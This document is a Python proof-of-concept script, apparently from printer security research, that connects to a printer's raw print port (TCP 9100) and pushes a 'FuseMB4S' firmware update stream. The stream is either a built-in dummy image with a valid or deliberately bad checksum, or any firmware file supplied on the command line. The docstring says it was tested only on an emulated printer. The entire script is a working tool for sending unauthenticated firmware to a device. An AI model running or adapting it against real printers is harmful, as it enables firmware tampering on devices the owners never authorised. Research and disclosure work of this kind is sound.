#!/usr/bin/env python3
"""Send a FuseMB4S update stream to a printer's raw print port (default TCP 9100).  NOT run against real hardware;
the identical byte sequence was delivered to the emulated printer in full-system QEMU (poc/qemu_fullsystem_run.txt, C).

usage: send_fuse.py <host> [port] <file.NEW | --tiny [--bad-sum]>
"""
import socket, sys

def tiny(bad=False):
    body = bytes((0x41 + (k * 7) % 26) for k in range(32))          # arbitrary payload: no valid firmware at all
    total = (sum(body) + (1 if bad else 0)) & 0xFFFFFFFF
    return b'FuseMB4S 00100000,00000020,%08X,' % total + body      # 36-byte ASCII header + Length bytes

args = sys.argv[1:]
host, port = args[0], 9100
if len(args) > 2:
    port = int(args[1])
data = tiny('--bad-sum' in args) if '--tiny' in args else open(args[-1], 'rb').read()
assert data[:9] == b'FuseMB4S ', 'not a FuseMB4S image'
s = socket.create_connection((host, port), timeout=10)
s.sendall(data)
s.shutdown(socket.SHUT_WR)
s.settimeout(5)
try:
    print('printer replied: %r' % s.recv(4096))
except OSError as e:
    print('printer closed the connection (%s)' % e)
print('sent %d bytes to %s:%d' % (len(data), host, port))
